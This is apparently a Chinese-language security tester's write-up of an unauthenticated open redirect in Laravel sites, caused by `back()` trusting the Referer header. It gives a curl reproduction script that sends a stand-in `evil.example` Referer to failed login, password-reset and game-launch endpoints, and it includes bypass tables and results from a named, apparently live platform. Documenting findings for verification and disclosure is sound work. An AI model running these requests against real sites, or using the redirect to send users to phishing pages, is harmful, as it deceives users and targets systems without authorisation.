# Laravel `redirect()->back()` 信任 Referer → 未认证开放重定向

## 原理
失败分支用 `redirect()->back()`，而 Laravel 在没有 session 内的 previous URL 时回落到 **请求头 Referer**，
且不对其做同源/白名单校验。于是服务端在官方域名上发出 `302 Location: <Referer 原值>`。
攻击者只需让受害者从一个自己控制的页面点进来（浏览器自动带 Referer），就能落在「官方域名 302 到钓鱼站」的链路上。

Laravel 的 `url()->previous()` 取值优先级：session `_previous.url` → `Referer` 头。
未登录用户没有 session previous，直接落到 Referer。

## 适用条件
- Laravel 站点，存在失败分支使用 `back()`（登录失败、忘记密码失败、游戏/第三方启动失败最常见）；
- 未认证即可触发（登录/忘记密码分支）；游戏启动分支需任一普通会话（平台注册常无验证码，可自建）；
- 验证者控制一个外部站点/链接，使受害者从该站点点击（浏览器带 Referer）；
- 只读验证：全部是失败分支，不产生业务状态变更。

## 复现
```bash
H='https://<target>'; J=cj.txt
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C="curl -sS -k --noproxy '*' -A $UA"

# ① 取 CSRF（Laravel 会话）
$C -c $J "$H/login" -o login.html
TOK=$(grep -oE 'name="_token" value="[^"]+"' login.html | head -1 | sed 's/.*value="//;s/"$//')

# ② 阳性：失败登录 + 外部 Referer → 302 到外部
$C -b $J -c $J -D - -o /dev/null -X POST "$H/login" \
   -H 'Content-Type: application/x-www-form-urlencoded' \
   -H 'Referer: https://evil.example/phish' \
   --data-urlencode "_token=$TOK" --data 'login=zzqqNoSuchUser&password=wrongpass123' \
   | grep -iE '^(HTTP/|location:)'

# ③ 阴性对照：同请求去掉 Referer → Location 必须回站内
$C -b $J -c $J -D - -o /dev/null -X POST "$H/login" \
   -H 'Content-Type: application/x-www-form-urlencoded' \
   --data-urlencode "_token=$TOK" --data 'login=zzqqNoSuchUser&password=wrongpass123' \
   | grep -iE '^(HTTP/|location:)'

# ④ 换一个失败分支复验（同样未认证）
$C -b $J -D - -o /dev/null -X POST "$H/forgot-password" \
   -H 'Content-Type: application/x-www-form-urlencoded' \
   -H 'Referer: https://evil.example/phish' \
   --data-urlencode "_token=$TOK" --data 'email=zzqq_no_such@example.com' \
   | grep -i '^location:'

# ⑤ 已登录分支（游戏启动失败，需任一普通会话）
$C -b cj2.txt -D - -o /dev/null \
   -H 'Referer: //evil.example/x' \
   "$H/user/games/playex/launch/bgaming_zzqqNoSuchGame" | grep -i '^location:'
```

## 判据
1. **有 Referer → Location 逐字等于 Referer**（含端口与 query 原样保留）；
2. **无 Referer → Location 回站内**（`/login`、`/user/dashboard`）——这一对照是决定性证据，排除「固定跳转」；
3. 协议相对形式 `//evil.example/x` 也生效（302 Location: `//evil.example/x`）；
4. `https://evil.example:8443/a?b=1` → Location 原样（端口/query 不丢）；
5. 同一机制在多个失败分支复现（登录、忘记密码、多个 provider 的 `/user/games/<p>/login`、`launch/<slug>`）。

本实例实测：无 Referer → `302 Location: https://api.bkapi.online/login`；
带 `Referer: https://evil.example/phish` → `302 Location: https://evil.example/phish`（350B）。
游戏启动分支：`bgaming_zzqqNoSuchGame`（不存在）、`bgaming_ElementsOfPower`（合法游戏、余额 0）均同样外跳；
`/user/games/{dbsport,kyboard,sabasport,tclottery,abboard}/login` 全部命中。

## 只在这一档生效的窄口径形式（记录以便少走弯路）
| Referer 取值 | 结果 |
|---|---|
| `https://evil.example/phish` | 外跳 ✅ |
| `//evil.example/x` | 外跳 ✅ |
| `https://evil.example:8443/a?b=1` | 外跳 ✅（端口+query 保留） |
| `javascript:alert(1)` / `data:text/...` / `https:evil.example` / `\\evil.example\x` | 被前置补成 `https://<本站>/...`，**不外跳** ❌ |
| 带原始 CRLF 的 Referer | requests 层拒绝；`%0d%0a` 编码未产生额外响应头 → **无 CRLF 头注入** ❌ |

## 影响与定级
- medium：需用户交互，但载体是登录/游戏启动链路，"官方域名登录失败后请重新登录"的钓鱼页欺骗性很高；
- 未认证即可触发（登录/忘记密码分支），无需任何账号；
- 失败分支页面只回通用公告，未泄露内部信息。

## 失败原因速查
| 现象 | 原因 |
|---|---|
| 有/无 Referer 的 Location 都是站内 | 该分支用 `route('...')` 而非 `back()`；或 session 里已有 `_previous.url`（先清 Cookie 再测） |
| 两个都外跳 | 你在跟一个固定跳转（如 `?redirect=`）而非 Referer 驱动，换判据 |
| 302 变成 200 带错误提示 | 表单校验在 CSRF 之前失败（缺 `_token`）；先 GET 取 token 并保持 Cookie |
| 419 Page Expired | CSRF token 与 Cookie 不同会话 |
| 000 / TLS EOF | 走了本地/平台代理，加 `--noproxy '*'` |